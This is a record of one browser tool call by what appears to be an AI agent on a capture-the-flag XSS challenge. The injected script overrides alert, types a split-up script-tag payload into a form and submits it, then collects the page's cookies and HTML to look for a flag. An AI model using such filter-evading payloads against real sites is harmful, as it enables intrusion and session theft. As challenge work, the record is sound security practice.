# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~20s, 通过真实表单提交触发服务端验证逻辑并检查flag","directly_call_identifier":"browser_real_form_submit_flag_check","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","js":"\u003c|TOOL_PARAM_js_RusQ|\u003e\n(async function(){\n  // Override alert to prevent blocking\n  window.__xss_triggered = false;\n  window.alert = function(m){ window.__xss_triggered = true; window.__xss_msg = m; };\n  window.prompt = function(m){ window.__xss_triggered = true; window.__xss_msg = m; return null; };\n  // Fill form and submit via native form action\n  var ta = document.querySelector('textarea[name=name]');\n  ta.value = \"\u003cscr\"+\"ipt\u003ealert('XSS')\u003c/scr\"+\"ipt\u003e\";\n  document.querySelector('form').submit();\n  // Wait for navigation\n  await new Promise(r =\u003e setTimeout(r, 2000));\n  // After navigation, check new page\n  var result = {\n    url: location.href,\n    title: document.title,\n    cookies: document.cookie,\n    bodyText: document.body ? document.body.innerText.slice(0,3000) : 'no body',\n    bodyHTML: document.body ? document.body.innerHTML.slice(0,3000) : 'no body',\n    responseHeaders: 'N/A (cannot read after navigation)',\n    meta_tags: Array.from(document.querySelectorAll('meta')).map(m =\u003e ({name:m.name,content:m.content}))\n  };\n  return JSON.stringify(result);\n})()\n\u003c|TOOL_PARAM_js_END_RusQ|\u003e","op":"eval","session":"xss-verify","timeout":25}}
```

